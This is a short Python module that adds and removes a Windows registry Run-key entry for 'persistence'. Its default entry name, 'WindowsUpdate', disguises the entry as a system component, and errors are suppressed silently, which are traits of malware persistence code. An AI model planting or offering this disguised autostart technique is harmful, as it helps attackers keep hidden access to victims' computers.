import os
import sys
import platform
import winreg

def add_registry_persistence(key_name="WindowsUpdate", executable_path=None):
    """
    Adds a registry run key for persistence on Windows.
    """
    if platform.system() != "Windows":
        return False
        
    try:
        if executable_path is None:
            executable_path = sys.executable
            
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                             r"Software\Microsoft\Windows\CurrentVersion\Run",
                             0,
                             winreg.KEY_SET_VALUE)
                             
        winreg.SetValueEx(key, key_name, 0, winreg.REG_SZ, executable_path)
        winreg.CloseKey(key)
        return True
    except Exception as e:
        return False

def remove_registry_persistence(key_name="WindowsUpdate"):
    """
    Removes the registry run key.
    """
    if platform.system() != "Windows":
        return False
        
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                             r"Software\Microsoft\Windows\CurrentVersion\Run",
                             0,
                             winreg.KEY_ALL_ACCESS)
                             
        winreg.DeleteValue(key, key_name)
        winreg.CloseKey(key)
        return True
    except Exception:
        return False
